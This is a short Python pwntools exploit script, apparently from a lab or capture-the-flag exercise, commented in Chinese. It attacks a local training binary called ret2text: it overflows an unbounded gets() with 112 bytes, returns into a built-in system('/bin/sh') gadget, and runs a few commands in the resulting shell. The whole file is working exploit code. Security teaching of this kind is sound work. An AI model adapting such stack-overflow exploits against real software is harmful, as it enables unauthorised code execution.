#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2text —— 存在后门函数片段 system("/bin/sh")
# 保护：No PIE / NX enabled / 无 canary
# 漏洞：main 中 gets(esp+0x1c) 无长度限制；返回地址偏移 0x70=112
# 利用：ret2text，直接返回到 0x0804863a（secure 中 "mov [esp], 0x8048763; call system@plt"）
from pwn import *
import os, sys, time

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
NAME = 'ret2text'

OFFSET = 0x70                 # 0x80486a7: lea eax,[esp+0x1c] -> gets；返回地址在 +0x70（gdb cyclic 验证为 112）
SYSTEM_SH = 0x0804863A        # secure 中 system("/bin/sh") 的代码片段起始
SHELL_CMD = b'id; echo PWNED; pwd; exit'

def main():
    log.info('target      = %s', os.path.join(BIN, NAME))
    log.info('offset      = %#x (%d)', OFFSET, OFFSET)
    log.info('ret2text    = %#x  (secure: mov [esp],0x8048763; call system@plt)', SYSTEM_SH)

    io = process(['./' + NAME], cwd=BIN)
    payload = b'A' * OFFSET + p32(SYSTEM_SH)
    log.info('payload len = %d', len(payload))
    io.sendline(payload)
    time.sleep(0.3)
    io.sendline(SHELL_CMD)
    out = io.recvall(timeout=3)
    sys.stdout.write(out.decode(errors='replace'))
    ok = b'PWNED' in out
    log.success('ret2text 拿到 shell：%s', ok)
    io.close()
    return 0 if ok else 1

if __name__ == '__main__':
    sys.exit(main())
